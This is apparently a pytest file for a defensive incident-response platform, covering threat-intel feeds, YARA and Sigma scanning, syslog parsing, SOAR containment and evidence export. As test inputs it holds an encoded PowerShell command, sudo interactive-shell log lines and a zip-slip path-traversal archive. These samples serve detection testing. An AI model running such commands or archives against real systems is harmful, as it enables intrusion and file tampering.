            f"/api/v1/cases/{cid}/dispatch",
            headers={"X-API-Key": "tok-adm"},
            json={"action_type": "ticket_webhook", "target_url": "https://jira.example.com/hook", "dry_run": True, "confirmed": False},
        )
        assert dry.status_code == 200
        assert dry.json()["status"] == "dry_run"

        with patch("src.api.collect_remote_winrm_telemetry", return_value=wres):
            wr = client.post(
                "/api/v1/collect/winrm",
                headers={"X-API-Key": "tok-adm"},
                json={"host": "10.0.0.5", "username": "Administrator", "password": "pw", "auto_investigate": False},
            )
            assert wr.status_code == 200
            assert wr.json()["hostname"] == "WIN-DC01"

        audit = client.get("/api/v1/audit", headers={"X-API-Key": "tok-view"})
        assert audit.status_code == 200
        assert len(audit.json()["events"]) >= 2

        jid = worker.enqueue_job(cid, {"llm_model": "llama3.1"})
        claimed = worker.claim_next_queued_job()
        assert claimed is not None and claimed["id"] == jid
        worker.update_job_status(jid, "COMPLETED")
        assert client.get("/api/v1/jobs", headers={"X-API-Key": "tok-view"}).status_code == 200


def test_offline_threat_feeds_cache_allowlist_and_in_memory_yara(tmp_path):
    from src.db import allowlist, case_manager
    from src.enrichment import threat_intel
    from src.parsers.sigma_scanner import validate_sigma_yaml
    from src.parsers.yara_scanner import scan_data_with_yara, validate_yara_source
    from src.reporting.soar_dispatcher import dispatch_soar_action
    from src.schema import ForensicArtifact

    test_db = str(tmp_path / "intel_allow.db")
    with patch.object(case_manager, "DB_PATH", test_db):
        case_manager.init_db()
        imp = threat_intel.import_offline_feed(
            "Feodo-C2",
            "indicator,threat_type,confidence\n198.51.100.77,QakBot C2,95\n203.0.113.88,TrickBot,90\n",
            fmt="csv",
        )
        assert imp["imported"] == 2
        assert len(threat_intel.list_offline_feeds()) == 1

        # Air-gapped enrichment works with empty API keys
        enriched = threat_intel.enrich_iocs(["198.51.100.77"], vt_key="", abuse_key="")
        assert enriched["198.51.100.77"]["offline_feeds"][0]["feed_name"] == "Feodo-C2"

        # Remote VT cache deduplicates repeated queries
        calls = 0

        def fake_vt_get(*args, **kwargs):
            nonlocal calls
            calls += 1
            return SimpleNamespace(
                status_code=200,
                json=lambda: {"data": {"attributes": {"last_analysis_stats": {"malicious": 9, "suspicious": 1, "harmless": 50}}}},
            )

        with patch("src.enrichment.threat_intel.requests.get", side_effect=fake_vt_get):
            first = threat_intel.query_virustotal("198.51.100.77", "vt-key")
            second = threat_intel.query_virustotal("198.51.100.77", "vt-key")
        assert calls == 1
        assert first["malicious"] == 9
        assert second["cached"] is True

        # Allowlist suppresses benign CIDR & blocks containment targeting corporate IPs
        allowlist.add_allowlist_entry("10.10.0.0/16", "cidr", "Internal Subnet")
        filtered, sup = allowlist.filter_allowlisted_artifacts([
            ForensicArtifact(timestamp="2026-10-12T00:00:00Z", source_type="HOST_NETSTAT", details="corp", ioc_detected="10.10.5.9"),
            ForensicArtifact(timestamp="2026-10-12T00:00:01Z", source_type="SIGMA_MATCH", details="hit 10.10.5.9", ioc_detected="Test"),
            ForensicArtifact(timestamp="2026-10-12T00:00:02Z", source_type="PCAP_C2_BEACON", details="ext", ioc_detected="198.51.100.77"),
        ])
        assert sup == 2
        assert len(filtered) == 2 and filtered[0].ioc_detected is None and filtered[1].ioc_detected == "198.51.100.77"
        try:
            dispatch_soar_action({"id": "c1"}, "containment_preview", command="iptables -A INPUT -s 10.10.5.9 -j DROP", dry_run=True)
            assert False, "Expected allowlist guard error"
        except ValueError:
            pass

    # In-memory YARA scanning & custom validators
    ym = scan_data_with_yara("cmd.exe /c powershell -enc SQBFAFgA", host="WS01")
    assert any(a.ioc_detected == "Suspicious_PowerShell_Encoded" for a in ym)
    assert validate_yara_source('rule Demo { strings: $a = "evil" condition: $a }') == ["Demo"]
    assert validate_sigma_yaml("title: T\ndetection:\n  selection:\n    Details|contains: x\n  condition: selection\n")["title"] == "T"


def test_cef_leef_syslog_tcp_diff_taxii_and_custom_rules(tmp_path):
    from src.collectors.live_ingest import SyslogTCPReceiver, parse_syslog_datagram
    from src.db import case_manager

    clear_live_buffer()
    cef = parse_syslog_datagram(
        "<134>CEF:0|PaloAlto|PAN-OS|11.0|THREAT|C2 Beacon|8|shost=fw01 suser=alice src=203.0.113.50 dst=10.0.0.5",
        peer_ip="10.0.0.1",
    )
    assert cef.source_type == "SYSLOG_CEF"
    assert cef.ioc_detected == "203.0.113.50"

    leef = parse_syslog_datagram(
        "LEEF:1.0|IBM|QRadar|7.5|AuthFail|identHostName=idp01\tusrName=bob\tsrc=198.51.100.66",
        peer_ip="10.0.0.2",
    )
    assert leef.source_type == "SYSLOG_LEEF"
    assert leef.ioc_detected == "198.51.100.66"

    rx = SyslogTCPReceiver(host="127.0.0.1", port=0)
    port = rx.start()
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=2) as sock:
            sock.sendall(b"CEF:0|Vendor|FW|1.0|100|PowerShell Alert|9|shost=pc02 src=185.220.101.9 msg=powershell -enc AAAA\n")
        time.sleep(0.3)
        buf = get_live_buffer(10)
        assert any(e.get("source_type") == "SYSLOG_CEF" and e.get("ioc_detected") == "185.220.101.9" for e in buf)
    finally:
        rx.stop()
        clear_live_buffer()

    test_db = str(tmp_path / "full_gov.db")
    custom_dir = str(tmp_path / "custom_rules")
    with patch.object(case_manager, "DB_PATH", test_db), \
         patch.dict("os.environ", {"SENTINEL_CUSTOM_RULES_DIR": custom_dir}):
        case_manager.init_db()
        c1 = case_manager.create_case("llama3.1")
        case_manager.update_case(
            c1,
            {
                "artifacts": [
                    {"timestamp": "2026-10-12T00:00:00Z", "source_type": "LINUX_SSH", "host": "h1", "user": "root", "details": "ok", "ioc_detected": "1.1.1.1"},
                ],
                "report": "Base",
            },
        )
        c2 = case_manager.create_case("llama3.1")
        case_manager.update_case(
            c2,
            {
                "artifacts": [
                    {"timestamp": "2026-10-12T00:00:00Z", "source_type": "LINUX_SSH", "host": "h1", "user": "root", "details": "ok", "ioc_detected": "1.1.1.1"},
                    {"timestamp": "2026-10-12T01:00:00Z", "source_type": "SIGMA_MATCH", "host": "h1", "user": "root", "details": "Critical MITRE: T1490", "ioc_detected": "vssadmin"},
                    {"timestamp": "2026-10-12T01:01:00Z", "source_type": "PCAP_HTTP", "host": "h1", "user": "root", "details": "beacon", "ioc_detected": "198.51.100.44"},
                ],
                "report": "Escalated T1490",
            },
        )
        client = TestClient(app)
        diff = client.get(f"/api/v1/cases/diff?base={c1}&target={c2}")
        assert diff.status_code == 200
        djson = diff.json()
        assert "198.51.100.44" in djson["added_iocs"]
        assert "T1490" in djson["new_ttps"]

        # SSE stream returns completed event frame
        sse = client.get(f"/api/v1/cases/{c2}/stream")
        assert sse.status_code == 200
        assert "COMPLETED" in sse.text

        # Custom rule save, test, list, delete + system status reflection
        save = client.post(
            "/api/v1/rules/custom",
            json={
                "rule_type": "sigma",
                "filename": "custom_test.yml",
                "content": "title: Custom Rule Hit\nstatus: experimental\ndescription: Test hit\nlogsource:\n  product: windows\ndetection:\n  selection:\n    Details|contains: evil_marker_xyz\n  condition: selection\ntags:\n  - attack.t1059\n",
            },
        )
        assert save.status_code == 200
        tested = client.post(
            "/api/v1/rules/test",
            json={
                "rule_type": "sigma",
                "content": "title: Dry\ndetection:\n  selection:\n    Details|contains: evil_marker_xyz\n  condition: selection\n",
                "sample_text": "cmd /c evil_marker_xyz",
            },
        )
        assert tested.status_code == 200 and tested.json()["matches_count"] == 1
        assert client.delete("/api/v1/rules/custom/sigma/custom_test.yml").status_code == 200

        # TAXII 2.1 feeds expose deduplicated indicators
        disc = client.get("/taxii2/")
        assert disc.status_code == 200 and "/taxii2/sentinel/" in disc.json()["api_roots"]
        objs = client.get("/taxii2/sentinel/collections/indicators/objects/")
        assert objs.status_code == 200
        patterns = [o["pattern"] for o in objs.json()["objects"]]
        assert "[ipv4-addr:value = '198.51.100.44']" in patterns


def test_map_reduce_copilot_history_and_rate_limit(tmp_path):
    from langchain_core.messages import AIMessage
    from src.agent import copilot, nodes
    from src.db import case_manager
    from src.schema import ForensicArtifact

    captured_calls = []

    class FakeLLM:
        def bind_tools(self, tools):
            return self

        def invoke(self, messages):
            captured_calls.append(messages)
            return AIMessage(content="Summarized batch cleanly.")

    # Map-reduce triggers across >25 artifacts
    many_arts = [
        ForensicArtifact(timestamp="2026-10-12T00:00:00Z", source_type="EVTX_4688", host="PC1", details=f"proc_{i}")
        for i in range(30)
    ]
    with patch("src.agent.nodes.get_llm", return_value=FakeLLM()):
        out = nodes.endpoint_analyst_node({"artifacts": many_arts, "llm_model": "llama3.1"})
    assert "Summarized batch cleanly." in out["endpoint_summary"]
    assert len(captured_calls) == 3  # 2 batches (25 + 5) + 1 reduce synthesis

    # Multi-turn Copilot forwards history turns
    captured_calls.clear()
    with patch("src.agent.copilot.get_llm", return_value=FakeLLM()):
        ans = copilot.answer_case_question(
            {"id": "c-hist", "llm_model": "llama3.1", "artifacts": []},
            question="And which user?",
            history=[{"question": "What IP attacked?", "answer": "185.220.101.5"}],
        )
    assert ans["answer"] == "Summarized batch cleanly."
    joined_hist = " ".join(str(m.content) for m in captured_calls[0])
    assert "185.220.101.5" in joined_hist

    # Rate limit enforcement (SENTINEL_RATE_LIMIT_PER_MIN=1)
    test_db = str(tmp_path / "rate.db")
    with patch.object(case_manager, "DB_PATH", test_db), \
         patch("src.api._enqueue_analysis", return_value="j1"), \
         patch("src.api._RATE_BUCKETS", new_callable=lambda: __import__("collections").defaultdict(lambda: __import__("collections").deque())), \
         patch.dict("os.environ", {"SENTINEL_RATE_LIMIT_PER_MIN": "1"}):
        case_manager.init_db()
        client = TestClient(app)
        assert client.post("/api/v1/demo").status_code == 200
        assert client.post("/api/v1/demo").status_code == 429


def test_zip_csv_parsers_fast_triage_and_chain_of_custody_export(tmp_path):
    import hashlib
    import io
    import zipfile
    from src.db import case_manager
    from src.parsers.archive_parser import parse_csv_logs, parse_zip_bundle

    csv_fp = tmp_path / "fw.csv"
    csv_fp.write_text("timestamp,host,user,src_ip,details\n2026-10-12T10:00:00Z,fw01,ops,198.51.100.33,Blocked outbound SSH\n")
    csv_arts = parse_csv_logs(str(csv_fp))
    assert len(csv_arts) == 1 and csv_arts[0].source_type == "CSV_LOG" and csv_arts[0].ioc_detected == "198.51.100.33"

    zip_fp = tmp_path / "bundle.zip"
    with zipfile.ZipFile(zip_fp, "w") as zf:
        zf.writestr("fw.csv", csv_fp.read_text())
        zf.writestr("app.log", "Oct 12 10:00:00 db-01 sudo: ops : COMMAND=/bin/bash -i\n")
    zip_arts = parse_zip_bundle(str(zip_fp))
    assert any(a.source_type == "CSV_LOG" for a in zip_arts)
    assert any(a.source_type == "LINUX_SYSLOG_SUDO" for a in zip_arts)

    bad_zip = tmp_path / "zipslip.zip"
    with zipfile.ZipFile(bad_zip, "w") as zf:
        zf.writestr("../../evil.log", "x")
    try:
        parse_zip_bundle(str(bad_zip))
        assert False, "Expected zip-slip ValueError"
    except ValueError:
        pass

    test_db = str(tmp_path / "fast_custody.db")
    with patch.object(case_manager, "DB_PATH", test_db):
        case_manager.init_db()
        client = TestClient(app)

        # Fast 0-LLM deterministic triage completes synchronously in background call via TestClient
        resp = client.post("/api/v1/demo?fast_mode=true")
        assert resp.status_code == 200
        cid = resp.json()["case_id"]
        for _ in range(30):
            st = client.get(f"/api/v1/cases/{cid}/status").json()
            if st["status"] == "COMPLETED":
                break
            time.sleep(0.05)
        detail = client.get(f"/api/v1/cases/{cid}").json()
        assert detail["status"] == "COMPLETED" and len(detail["artifacts"]) >= 3

        # Case triage notes & IOC verdicts persistence
        up = client.put(
            f"/api/v1/cases/{cid}/triage",
            json={"notes": "Confirmed lateral movement via PCAP + EVTX.", "ioc_verdicts": {"10.10.10.50": "CONFIRMED"}},
        )
        assert up.status_code == 200
        assert up.json()["ioc_verdicts"]["10.10.10.50"] == "CONFIRMED"

        # Chain-of-custody ZIP with verified MANIFEST.sha256
        zresp = client.get(f"/api/v1/cases/{cid}/export-zip")
        assert zresp.status_code == 200 and zresp.headers["content-type"] == "application/zip"
        with zipfile.ZipFile(io.BytesIO(zresp.content), "r") as zf:
            names = set(zf.namelist())
            assert {"report.md", "report.html", "artifacts.csv", "artifacts.jsonl", "stix_bundle.json", "triage_notes.json", "MANIFEST.sha256"} <= names
            manifest = zf.read("MANIFEST.sha256").decode("utf-8").strip().splitlines()
            for line in manifest:
                digest, fname = line.split("  ", 1)
                assert hashlib.sha256(zf.read(fname)).hexdigest() == digest


def test_mitre_multi_entity_kb_burst_escalation_soar_formats_and_forwarder(tmp_path):
    from src.agent.tools import lookup_mitre
    from src.collectors import live_ingest
    from src.db import audit_auth, case_manager
    from src.kb import ingest_mitre, retriever
    from src.reporting.soar_dispatcher import dispatch_soar_action, format_soar_webhook_payload

    # 1. STIX Multi-Entity ChromaDB ingestion (technique, group, software, mitigation)
    chroma_dir = str(tmp_path / "chroma_multi")
    synthetic_stix = {
        "type": "bundle",
        "id": "bundle--test",
        "objects": [
            {
                "type": "attack-pattern",
                "id": "attack-pattern--1",
                "name": "PowerShell",
                "description": "Adversaries abuse PowerShell scripts for execution.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "T1059.001"}],
            },
            {
                "type": "intrusion-set",
                "id": "intrusion-set--1",
                "name": "APT29",
                "description": "Russian espionage group targeting cloud and endpoints.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "G0016"}],
            },
            {
                "type": "malware",
                "id": "malware--1",
                "name": "Cobalt Strike",
                "description": "Commercial adversary simulation tool used for C2 beacons.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "S0154"}],
            },
            {
                "type": "course-of-action",
                "id": "course-of-action--1",
                "name": "Execution Prevention",
                "description": "Block unauthorized script interpreters via application allowlisting.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "M1038"}],
            },
            {
                "type": "relationship",
                "id": "rel--1",
                "relationship_type": "uses",
                "source_ref": "intrusion-set--1",
                "target_ref": "malware--1",
            },
        ],
    }
    count = ingest_mitre.ingest_stix_bundle(synthetic_stix, db_path=chroma_dir)
    assert count == 4
    grp_hits = retriever.get_mitre_mapping("espionage group cloud", top_k=1, category="group", db_path=chroma_dir)
    assert grp_hits and grp_hits[0]["technique_id"] == "G0016" and grp_hits[0]["category"] == "group"
    mit_hits = retriever.get_mitre_mapping("application allowlisting script block", top_k=1, category="mitigation", db_path=chroma_dir)
    assert mit_hits and mit_hits[0]["technique_id"] == "M1038" and mit_hits[0]["category"] == "mitigation"
    with patch("src.agent.tools.get_mitre_mapping", return_value=grp_hits):
        tool_out = lookup_mitre.invoke({"query": "APT29", "category": "group"})
        assert "[GROUP] ID: G0016" in tool_out

    # 2. Persistent SQLite Live Telemetry + Burst Auto-Escalation + Promote Selected API
    test_db = str(tmp_path / "burst.db")
    with patch.object(case_manager, "DB_PATH", test_db), \
         patch("src.api._enqueue_analysis", return_value="job-burst-1"):
        case_manager.init_db()
        audit_auth.init_audit_table()
        live_ingest.init_live_tables()
        client = TestClient(app)

        upd = client.put(
            "/api/v1/live/escalation",
            json={"enabled": True, "threshold": 2, "window_minutes": 10, "cooldown_minutes": 5, "fast_mode": True, "llm_model": "llama3.1"},
        )
        assert upd.status_code == 200 and upd.json()["enabled"] is True

        r1 = client.post("/api/v1/ingest/webhook", json={"host": "h-burst", "source": "sshd", "message": "Failed password from 203.0.113.10", "ioc": "203.0.113.10"})
        assert r1.status_code == 200 and r1.json()["burst_case_id"] is None

        r2 = client.post("/api/v1/ingest/webhook", json={"host": "h-burst", "source": "sshd", "message": "sudo: ops : COMMAND=/bin/bash -i", "ioc": "203.0.113.11"})
        assert r2.status_code == 200 and r2.json()["burst_case_id"] is not None

        # Promote selected events manually
        esc = client.post(
            "/api/v1/live/escalate",
            json={"artifacts": [{"timestamp": "2026-10-12T00:00:00Z", "source_type": "WEBHOOK_EVENT", "details": "alert", "ioc_detected": "1.2.3.4"}], "fast_mode": True},
        )
        assert esc.status_code == 200 and esc.json()["artifacts_count"] == 1

        # 3. Multi-format SOAR Webhooks (Slack/Teams/TheHive) & Remote SSH Containment
        sample_case = {"id": "case-soar-1", "severity": "CRITICAL", "severity_score": 85, "artifacts": [{"ioc_detected": "198.51.100.77"}]}
        slack_p = format_soar_webhook_payload(sample_case, "slack")
        assert "blocks" in slack_p and "198.51.100.77" in json.dumps(slack_p)
        teams_p = format_soar_webhook_payload(sample_case, "teams")
        assert teams_p["@type"] == "MessageCard"
        hive_p = format_soar_webhook_payload(sample_case, "thehive")
        assert hive_p["source"] == "SENTINEL" and hive_p["severity"] == 4

        with patch("src.reporting.soar_dispatcher.run_ssh_containment_command", return_value={"host": "10.0.0.5", "exit_code": 0, "stdout": "Rule added", "stderr": ""}) as mock_ssh_exec:
            dry = dispatch_soar_action(sample_case, "remote_ssh_contain", command="iptables -A OUTPUT -d 198.51.100.77 -j DROP", ssh_host="10.0.0.5", dry_run=True)
            assert dry["status"] == "dry_run" and mock_ssh_exec.call_count == 0

            live = dispatch_soar_action(
                sample_case,
                "remote_ssh_contain",
                command="iptables -A OUTPUT -d 198.51.100.77 -j DROP",
                ssh_host="10.0.0.5",
                ssh_username="ubuntu",
                ssh_password="pw",
                dry_run=False,
                confirmed=True,
            )
            assert live["status"] == "executed" and live["exit_code"] == 0 and mock_ssh_exec.call_count == 1

    # 4. Zero-dependency endpoint forwarder dry collect smoke test
    from scripts import sentinel_forwarder
    with patch("scripts.sentinel_forwarder._run_cmd", return_value="PID USER COMMAND\n10 root /usr/sbin/sshd"):
        fev = sentinel_forwarder.collect_host_events(include_processes=True, include_sockets=False, include_logs=False)
        assert len(fev) == 1 and fev[0]["source_type"] == "HOST_PROCESS"
